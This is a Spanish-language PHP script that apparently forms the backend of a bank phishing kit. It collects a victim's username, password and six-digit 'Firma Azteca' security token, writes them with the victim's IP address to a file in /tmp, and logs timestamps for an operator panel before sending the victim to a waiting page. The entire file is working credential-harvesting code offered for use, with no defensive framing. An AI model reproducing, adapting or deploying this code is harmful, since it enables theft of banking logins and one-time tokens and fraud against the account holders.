<?php
session_start();

$ip_cliente = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'IP Desconocida';
if (strpos($ip_cliente, ',') !== false) {
    $ip_parts = explode(',', $ip_cliente);
    $ip_cliente = trim($ip_parts[0]);
}
$ip_cliente = trim($ip_cliente);

$ruta_datos = "/tmp/datos.txt";
$ruta_tiempos = "/tmp/token_tiempo.txt";

if (!file_exists($ruta_datos)) { @file_put_contents($ruta_datos, ""); }
if (!file_exists($ruta_tiempos)) { @file_put_contents($ruta_tiempos, ""); }

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $es_ajax = isset($_POST['ajax']) && $_POST['ajax'] === '1';
    
    if (isset($_POST['token_completo'])) {
        $token = preg_replace('/[^0-9]/', '', trim($_POST['token_completo']));
        
        if (strlen($token) !== 6) {
            if ($es_ajax) { echo 'ERROR_TOKEN'; exit(); }
            else { header("Location: acces.php?error=vencido"); exit(); }
        }
        
        $usuario = $_SESSION['usuario'] ?? null;
        $clave   = $_SESSION['clave']   ?? null;
        
        if ($usuario === null || $clave === null) {
            if ($es_ajax) { echo 'ERROR_SESION'; exit(); }
            else { header("Location: index.php"); exit(); }
        }

        $registro = "Fecha: " . date("Y-m-d H:i:s") 
                  . " | IP: " . $ip_cliente 
                  . " | Usuario/Cuenta: " . $usuario 
                  . " | Clave: " . $clave 
                  . " | Firma Azteca / Token: " . $token 
                  . " | Estado: Token Recibido\n";

        @file_put_contents($ruta_datos, $registro, FILE_APPEND | LOCK_EX);

        // 🆕 REGISTRAR TIMESTAMP DEL ENVÍO DEL TOKEN (para el contador del panel)
        $timestamp_registro = $usuario . "|" . time() . PHP_EOL;
        @file_put_contents($ruta_tiempos, $timestamp_registro, FILE_APPEND | LOCK_EX);

        if ($es_ajax) {
            header('Content-Type: text/plain; charset=utf-8');
            echo 'OK';
            exit();
        } else {
            header("Location: espera.php");
            exit();
        }
    }
    
    if ($es_ajax) { echo 'ERROR_SIN_TOKEN'; exit(); }
    else { header("Location: index.php"); exit(); }
}

header("Location: index.php");
exit();
?>
